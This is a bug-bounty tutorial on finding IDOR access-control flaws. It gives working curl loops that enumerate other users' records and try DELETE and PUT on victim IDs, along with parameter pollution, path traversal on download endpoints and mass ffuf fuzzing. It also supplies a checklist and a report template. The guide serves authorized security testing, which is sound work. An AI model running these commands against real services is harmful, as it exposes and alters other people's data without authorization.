# IDOR — Insecure Direct Object Reference

IDOR is one of the highest-paying bug classes in bug bounty, and it's also one of the most commonly missed by automated scanners. The reason is simple — a scanner doesn't know what data belongs to you and what belongs to someone else. That judgment call requires two accounts and a human.

**CWE:** CWE-639 | **OWASP:** A01:2021 Broken Access Control  
**Typical Payout:** $200 (Low) to $10,000+ (Critical)

---

## What You're Actually Looking For

The core question with any IDOR is: *does this endpoint verify that the requesting user owns the resource they're asking for?*

If I can request `/api/invoices/1042` with my token and get back your invoice — that's IDOR. The app is trusting the ID in the URL instead of checking session ownership.

The tricky part is that authorization checks are often inconsistent. An app might protect `GET /invoices/1042` but forget to protect `DELETE /invoices/1042`. Or it might check ownership on the main endpoint but miss it on an export endpoint. These gaps are where the bounties are.

---

## Step 1 — Map Every ID in the App

Before you test anything, spend time just using the app normally and writing down every place you see an ID — in the URL, in request bodies, in response fields that get used in later requests.

Common patterns to watch for:

```
/api/users/12345
/api/orders?id=9982
/api/files/download?file=report_march.pdf
/api/messages/thread/8821
/api/v2/accounts/ACC-00192
```

Collect them from URL history too:

```bash
waybackurls target.com | grep -E "id=|user=|uid=|account=|order=|file=" | sort -u
```

Also pull IDs out of JS bundles — apps often reference internal endpoints in their frontend code:

```bash
curl -s https://target.com/static/app.js | grep -oE '"(/api/[^"]+)"' | sort -u
```

---

## Step 2 — Set Up Two Test Accounts

This is non-negotiable. You need two accounts you control to test IDOR properly. Never touch real user data.

```
Account A (your attacker):  attacker@youremail.com  →  token_A
Account B (your victim):    victim@youremail.com    →  token_B
```

The basic workflow: create a resource with Account B, note the ID, then try to access it using Account A's token. If it works — that's your bug.

```bash
# Create a note as victim (B)
curl -s -X POST "https://api.target.com/notes" \
  -H "Authorization: Bearer $TOKEN_B" \
  -d '{"content": "private victim note"}'
# → {"id": 9921, "content": "private victim note"}

# Try to read it as attacker (A) — should return 403
curl -s "https://api.target.com/notes/9921" \
  -H "Authorization: Bearer $TOKEN_A"
# If you get the note back → IDOR confirmed
```

---

## Step 3 — Know Your ID Types

### Integer IDs

The most common type. Just increment or decrement around your own IDs.

```bash
for id in $(seq 9910 9930); do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $TOKEN_A" \
    "https://api.target.com/orders/$id")
  echo "$id → $status"
done
```

Any `200` that isn't your own resource is a finding.

---

### UUIDs

UUIDs look random but they leak constantly — in email subjects, error messages, referrer headers, admin panels, even other API responses. Collect every UUID you see legitimately, then try them on other endpoints.

```bash
# Harvest UUIDs from your own API responses
curl -s "https://api.target.com/messages" -H "Authorization: Bearer $TOKEN_A" | \
  grep -oE '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'
```

---

### Base64 or Encoded IDs

These look opaque but are just encoded integers underneath.

```bash
# Decode
echo "dXNlcjoxMjM=" | base64 -d
# → user:123

# Modify and re-encode
echo -n "user:124" | base64
# → dXNlcjoxMjQ=

curl -s "https://api.target.com/profile/dXNlcjoxMjQ=" \
  -H "Authorization: Bearer $TOKEN_A"
```

---

### Predictable Patterns

Some apps use formats like `ORD-2024-00192` or `INV-JUN-00044`. These are just sequential integers with decoration — iterate the suffix.

```bash
for i in $(seq 100 200); do
  curl -s "https://api.target.com/orders/ORD-2024-00$i" \
    -H "Authorization: Bearer $TOKEN_A" | jq -r '.customer_email // empty'
done
```

---

## Step 4 — Test Every HTTP Method Separately

This is one of the most common IDOR misses. Developers often add auth checks on GET but forget DELETE, PUT, or PATCH.

```bash
VICTIM_ID=9921

# GET might be protected
curl -s -X GET "https://api.target.com/notes/$VICTIM_ID" \
  -H "Authorization: Bearer $TOKEN_A"
# → 403

# DELETE might not be
curl -s -X DELETE "https://api.target.com/notes/$VICTIM_ID" \
  -H "Authorization: Bearer $TOKEN_A"
# → 200 (you just deleted someone else's data)

# PUT — overwrite victim's content
curl -s -X PUT "https://api.target.com/notes/$VICTIM_ID" \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"content": "overwritten"}'
```

---

## Step 5 — Parameter Pollution

Some apps check the ID in one place but use it from another. Sending the same parameter twice can confuse the parser.

```bash
# Which one does the server actually use?
GET /api/profile?user_id=YOUR_ID&user_id=9921
GET /api/profile?user_id=9921&user_id=YOUR_ID

# Same trick in JSON
{"user_id": "YOUR_ID", "user_id": 9921}
```

---

## Step 6 — File Download Endpoints

File endpoints are often missed entirely because they don't follow the `/resource/{id}` pattern. Look for:

```bash
GET /download?file=invoice_user9921.pdf
GET /api/attachments/48403605
GET /files/export?name=report_march.pdf
```

Test with path traversal combined with ID swapping:

```bash
curl -s "https://api.target.com/download?file=../users/9922/invoice.pdf" \
  -H "Authorization: Bearer $TOKEN_A"
```

---

## Step 7 — Mass Testing with FFuF

Once you've confirmed a parameter is vulnerable manually, use FFuF to scan a range:

```bash
seq 9900 9999 > /tmp/ids.txt

ffuf -w /tmp/ids.txt:FUZZ \
  -u "https://api.target.com/orders/FUZZ" \
  -H "Authorization: Bearer $TOKEN_A" \
  -mc 200 \
  -o results.json
```

Filter out your own IDs from the results, then check if the responses contain other users' data.

---

## Checklist

```
[ ] Integer IDs — test ±50 around your own
[ ] UUID — collect from all API responses, try across all endpoints
[ ] Base64/encoded — decode, modify, re-encode
[ ] HTTP methods — GET, POST, PUT, PATCH, DELETE each tested separately
[ ] Parameter pollution — duplicate the ID param
[ ] File downloads — path traversal + ID swap
[ ] Batch/array endpoints — /api/items/[id1,id2,id3]
[ ] GraphQL — test every node with another user's ID
[ ] Export endpoints — /api/export?user=OTHER_ID
[ ] Admin endpoints — /api/admin/users/OTHER_ID
[ ] Email links — does invite/confirm URL contain another user's ID?
```

---

## How to Rate Severity

| What You Can Access | Severity |
|---------------------|----------|
| Another user's PII (name, email, address) | High |
| Financial records (transactions, card info) | Critical |
| Medical or health data | Critical |
| Modify or delete another user's data | High–Critical |
| Full account takeover via IDOR | Critical |
| Non-sensitive metadata only | Low–Info |

---

## Report Template

```
Title: IDOR on GET /api/orders/{id} — any authenticated user can read other users' orders

Severity: High

Steps to Reproduce:
1. Log in as Account A (attacker) — token: eyJ...
2. Log in as Account B (victim) — create an order, note the ID (e.g. 9921)
3. With Account A's token, send:
   GET /api/orders/9921
   Authorization: Bearer <Account A token>
4. Response returns Account B's full order details including shipping address
   and payment method last 4 digits

Impact:
Any authenticated user can enumerate and read the complete order history
of any other user on the platform.

Evidence:
[curl command + response screenshot]
```
